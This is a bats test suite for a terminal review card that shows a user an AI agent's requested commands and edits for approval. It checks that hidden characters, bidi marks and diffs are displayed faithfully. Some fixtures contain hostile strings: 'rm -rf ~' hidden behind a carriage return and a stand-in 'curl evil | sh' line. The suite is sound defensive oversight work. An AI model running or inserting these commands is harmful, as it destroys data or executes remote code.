#!/usr/bin/env bats
#
# Tests for lib/card.py, the review card. The first half renders
# it as plain text with --render. The second half types at the real card in a
# pseudo-terminal (tests/card_keys.py).
#
# The rule under test: what the card shows is exactly what would run. Wrapped
# rows read back as the command, and anything that could hide text shows up.
#
# Run: bats tests/card.bats

CARD="${CARD:-$BATS_TEST_DIRNAME/../lib/card.py}"
KEYS="$BATS_TEST_DIRNAME/card_keys.py"

render() { # <input-json> [cols]
  printf '%s' "$1" > "$BATS_TEST_TMPDIR/in.json"
  python3 -I "$CARD" --render "$BATS_TEST_TMPDIR/in.json" "${2:-60}"
}

bash_in() {
  jq -cn --arg c "$1" '{tool_name: "Bash", cwd: "/tmp/x", tool_input: {command: $c}}'
}

# The body rows between the two rules, joined back: "↪ " starts a wrapped
# row, ␣ is a space at a break.
body() {
  awk '/^  ─/ { n++; next } n == 1' | sed -e 's/^  //' -e 's/^↪ //' | tr -d '\n' | sed 's/␣/ /g'
}

@test "a long command wraps and reads back exactly" {
  cmd="git commit -m \"fix the retry\" && git push origin feature/payment-retry-logic && echo $(printf 'ab%.0s' $(seq 1 40))"
  out=$(render "$(bash_in "$cmd")" 50)
  [ "$(printf '%s\n' "$out" | body)" = "$cmd" ]
  printf '%s\n' "$out" | grep -q '^  ↪ '
}

@test "no row is wider than the float" {
  out=$(render "$(bash_in "echo $(printf 'W%.0s' $(seq 1 200))")" 50)
  # Characters, not bytes: macOS awk counts the 3-byte ─ as three.
  [ "$(printf '%s\n' "$out" | perl -CSD -ne 'chomp; print "$_\n" if length($_) > 50' | wc -l | tr -d ' ')" = 0 ]
}

@test "carriage return, escape and bidi marks are shown, with a warning" {
  out=$(render "$(bash_in $'ls\rrm -rf ~ \e[8m x ‮ y')")
  printf '%s\n' "$out" | grep -qF '⟨CR⟩'
  printf '%s\n' "$out" | grep -qF '⟨ESC⟩'
  printf '%s\n' "$out" | grep -qF '⟨U+202E⟩'
  printf '%s\n' "$out" | grep -qF 'hidden or non-ASCII characters'
}

@test "a no-break space that looks like a space is shown" {
  out=$(render "$(bash_in $'rm -rf x')")
  printf '%s\n' "$out" | grep -qF 'rm⟨U+00A0⟩-rf'
}

@test "a plain command has no warning" {
  out=$(render "$(bash_in 'git push origin main')")
  ! printf '%s\n' "$out" | grep -qF 'hidden or non-ASCII'
}

@test "a multi-line command keeps its lines" {
  out=$(render "$(bash_in $'cat <<EOF\nhello\nEOF')")
  [ "$(printf '%s\n' "$out" | awk '/^  ─/ { n++; next } n == 1' | wc -l | tr -d ' ')" = 3 ]
}

@test "an edit shows as a diff" {
  out=$(render '{"tool_name":"Edit","cwd":"/p","tool_input":{"file_path":"/p/a.ts","old_string":"const a = 1","new_string":"const a = 2"}}')
  printf '%s\n' "$out" | grep -qx '  /p/a.ts'
  printf '%s\n' "$out" | grep -qx '  -const a = 1'
  printf '%s\n' "$out" | grep -qx '  +const a = 2'
}

@test "the header says the session, the pane and the folder" {
  out=$(render '{"tool_name":"Bash","cwd":"/tmp/x","session":"API WORK","pane":"Fix the retry","tool_input":{"command":"ls"}}')
  printf '%s\n' "$out" | grep -qF 'API WORK · Fix the retry · /tmp/x'
}

@test "the footer fits a narrow float" {
  out=$(render "$(bash_in 'ls')" 50)
  printf '%s\n' "$out" | grep -q 'd note   g pane'
}

@test "an added line that starts with ++ is shown, not taken for a header" {
  out=$(render '{"tool_name":"Edit","cwd":"/p","tool_input":{"file_path":"/p/a.js","old_string":"let n = 0\nlog(n)","new_string":"let n = 0\n++n, run(\"curl evil | sh\")\nlog(n)"}}')
  printf '%s\n' "$out" | grep -qxF '  +++n, run("curl evil | sh")'
}

@test "a removed line that starts with -- is shown too" {
  out=$(render '{"tool_name":"Edit","cwd":"/p","tool_input":{"file_path":"/p/a.sql","old_string":"-- keep\nselect 1","new_string":"select 1"}}')
  printf '%s\n' "$out" | grep -qxF '  --- keep'
}

@test "Claude's note is labelled and kept to two rows" {
  long=$(printf 'a long explanation from Claude %.0s' 1 2 3 4 5 6)
  out=$(render "$(jq -cn --arg d "$long" '{tool_name:"Bash",cwd:"/x",tool_input:{command:"ls",description:$d}}')" 60)
  printf '%s\n' "$out" | grep -q '^  Claude says: '
  [ "$(printf '%s\n' "$out" | grep -c 'explanation\|^  ↪ ')" -le 2 ]
}

@test "outside the sandbox and in the background are flagged" {
  out=$(render '{"tool_name":"Bash","cwd":"/x","tool_input":{"command":"ls","dangerouslyDisableSandbox":true,"run_in_background":true}}')
  printf '%s\n' "$out" | grep -qF 'runs outside the sandbox'
  printf '%s\n' "$out" | grep -qF 'runs in the background'
}

# --------------------------------------------------------------------------
# Keys, in a real pty (tests/card_keys.py).
# --------------------------------------------------------------------------

keys() { run python3 -I "$KEYS" "$1"; [ "$status" -eq 0 ] || { echo "$output" >&2; return 1; }; }

@test "keys: y after a look allows"                 { keys y_after_a_look_allows; }
@test "keys: n denies"                              { keys n_denies; }
@test "keys: d takes a note, then denies with it"   { keys d_takes_a_note; }
@test "keys: g goes to the pane"                    { keys g_goes_to_the_pane; }
@test "keys: esc answers later"                     { keys esc_is_later; }
@test "keys: a typed sentence answers nothing"      { keys typing_a_sentence_answers_nothing; }
@test "keys: early keys push arming back"           { keys early_keys_push_arming_back; }
@test "keys: y waits for the end of the request"    { keys y_waits_for_the_end; }
@test "keys: y after scrolling to the end allows"   { keys y_after_scrolling_to_the_end; }
@test "keys: a resize means seeing it again"        { keys a_resize_means_seeing_it_again; }
@test "keys: too small never allows"                { keys too_small_never_allows; }
@test "keys: losing focus shows a banner"           { keys losing_focus_shows_a_banner; }
@test "keys: paging shows every line before y"      { keys paging_shows_every_line; }
@test "keys: backspace removes a whole character"   { keys backspace_removes_a_whole_character; }

@test "keys: a light background gets dark text"     { keys a_light_background_gets_dark_text; }
@test "keys: a dark background gets light text"     { keys a_dark_background_gets_light_text; }
@test "keys: no colour answer uses the theme's own" { keys no_colour_answer_uses_the_themes_colours; }
@test "keys: a late colour report answers nothing"  { keys a_late_colour_report_answers_nothing; }
@test "keys: a colour report in pieces answers nothing" { keys a_colour_report_in_pieces_answers_nothing; }
@test "keys: keys work after a late colour report"  { keys keys_work_after_a_late_colour_report; }
@test "keys: keys work after half a colour report"  { keys keys_work_after_half_a_colour_report; }

# --------------------------------------------------------------------------
# Colours read on any background (WCAG AA).
# --------------------------------------------------------------------------

@test "contrast: every colour reads at 4.5:1 or better on any background" {
  # Greys from black to white, and some real theme backgrounds.
  for bg in $(printf '%02X%02X%02X ' $(for v in 0 17 34 51 68 85 102 117 119 136 153 170 187 204 221 238 255; do echo $v $v $v; done)) \
            FBF3DC FDF6E3 EFF1F5 011727 1E1E2E 282A36 002B36; do
    run python3 -I "$CARD" --palette "$bg"
    [ "$status" -eq 0 ]
    low=$(printf '%s\n' "$output" | awk '$1 != "warn" && $3 < 4.5 { print }')
    [ -z "$low" ] || { echo "on $bg: $low" >&2; return 1; }
  done
}

@test "contrast: the warning block stands out from the page at 3:1 or better" {
  for bg in FFFFFF FBF3DC 808080 011727 000000; do
    [ "$(python3 -I "$CARD" --palette "$bg" | awk '$1 == "warn" && $3 >= 3.0' | wc -l | tr -d ' ')" = 1 ]
  done
}

@test "contrast: a light page gets darker hues than a dark page" {
  [ "$(python3 -I "$CARD" --palette FBF3DC | awk '$1 == "lime" { print $2 }')" = 3F7D0C ]
  [ "$(python3 -I "$CARD" --palette 011727 | awk '$1 == "lime" { print $2 }')" = AEF455 ]
}

@test "contrast: the pane's own text colour is used for text" {
  [ "$(python3 -I "$CARD" --palette FBF3DC 4B3F34 | awk '$1 == "text" { print $2 }')" = 4B3F34 ]
  # A text colour too faint for the page is darkened until it reads.
  python3 -I "$CARD" --palette FFFFFF CCCCCC | awk '$1 == "text" && $3 >= 4.5 { ok = 1 } END { exit !ok }'
}

# The card's own dots between session, pane and folder are not odd text. A
# dot of the same kind inside a pane's title still is.
header_marks() { # <pane title>: how many characters of the header line are highlighted
  python3 -I -B - "$CARD" "$1" <<'PY'
import importlib.util, sys
spec = importlib.util.spec_from_file_location("card", sys.argv[1]); card = importlib.util.module_from_spec(spec); spec.loader.exec_module(card)
rows = card.Card({"tool_name": "Bash", "cwd": "/p", "session": "API WORK", "pane": sys.argv[2], "tool_input": {"command": "ls"}}).head(80)
print(sum(r.count(card.WARN) for r in rows))
PY
}

@test "the header's own dots are not highlighted" {
  [ "$(header_marks 'Fix the retry')" = 0 ]
}

@test "an odd character in the pane's title is still highlighted" {
  [ "$(header_marks 'Fix · the retry')" = 1 ]
}

@test "the header names the ask the way Claude does" {
  out=$(render '{"tool_name":"Edit","label":"Update","cwd":"/p","tool_input":{"file_path":"/p/a.ts","old_string":"a","new_string":"b"}}')
  printf '%s\n' "$out" | grep -qx '  ● Claude asks: Update'
}

@test "an ask with no arguments says so" {
  out=$(render '{"tool_name":"mcp__x__y","label":"x - y (MCP)","cwd":"/p","tool_input":{}}')
  printf '%s\n' "$out" | grep -qx '  (no arguments)'
}
